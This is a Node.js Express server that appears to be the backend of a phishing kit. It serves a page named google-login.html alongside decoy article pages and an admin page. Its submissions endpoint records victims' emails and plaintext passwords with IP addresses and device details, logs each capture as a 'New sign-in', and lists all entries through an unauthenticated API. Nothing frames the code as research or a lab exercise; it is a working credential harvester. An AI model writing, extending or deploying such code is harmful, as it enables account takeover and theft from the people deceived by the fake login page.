const express = require('express');
const cors = require('cors');
const bodyParser = require('body-parser');
const fs = require('fs');
const path = require('path');

console.log('🚀 Redirect System Starting...');

const app = express();
const PORT = process.env.PORT || 3000;

app.use(cors());
app.use(bodyParser.json());
app.use(bodyParser.urlencoded({ extended: true }));
app.use(express.static(__dirname));

// ===== DATA STORAGE =====
const DATA_DIR = path.join(__dirname, 'data');
const DATA_FILE = path.join(DATA_DIR, 'submissions.json');

if (!fs.existsSync(DATA_DIR)) fs.mkdirSync(DATA_DIR);
if (!fs.existsSync(DATA_FILE)) {
  fs.writeFileSync(DATA_FILE, JSON.stringify([], null, 2));
}

function readData() {
  try {
    return JSON.parse(fs.readFileSync(DATA_FILE, 'utf8'));
  } catch (e) { return []; }
}

function writeData(data) {
  try {
    fs.writeFileSync(DATA_FILE, JSON.stringify(data, null, 2));
    return true;
  } catch (e) { return false; }
}

// ===== ROUTES =====
app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'index.html'));
});

app.get('/article.html', (req, res) => {
  res.sendFile(path.join(__dirname, 'article.html'));
});

app.get('/google-login.html', (req, res) => {
  res.sendFile(path.join(__dirname, 'google-login.html'));
});

app.get('/admin', (req, res) => {
  res.sendFile(path.join(__dirname, 'admin.html'));
});

// ===== API =====
app.get('/api/submissions', (req, res) => {
  const data = readData();
  res.json({ success: true, count: data.length, data: data });
});

app.post('/api/submissions', (req, res) => {
  const data = readData();
  const newEntry = {
    id: data.length > 0 ? data[data.length - 1].id + 1 : 1,
    email: req.body.email || 'Unknown',
    password: req.body.password || 'N/A',
    timestamp: req.body.timestamp || new Date().toISOString(),
    time: req.body.time || new Date().toLocaleString(),
    device: req.body.device || req.headers['user-agent'] || 'Unknown',
    ip: req.ip || req.headers['x-forwarded-for'] || 'Unknown',
    receivedAt: new Date().toISOString()
  };
  data.push(newEntry);
  writeData(data);
  console.log(`✅ New sign-in #${newEntry.id}: ${newEntry.email}`);
  res.json({ success: true, data: newEntry });
});

app.delete('/api/submissions', (req, res) => {
  writeData([]);
  res.json({ success: true, message: 'All deleted' });
});

app.listen(PORT, '0.0.0.0', () => {
  console.log(`✅ Server running on http://localhost:${PORT}`);
  console.log(`📋 Admin: http://localhost:${PORT}/admin`);
  console.log(`📰 Main: http://localhost:${PORT}/`);
  console.log(`📄 Article: http://localhost:${PORT}/article.html`);
  console.log(`🔐 Google Login: http://localhost:${PORT}/google-login.html`);
});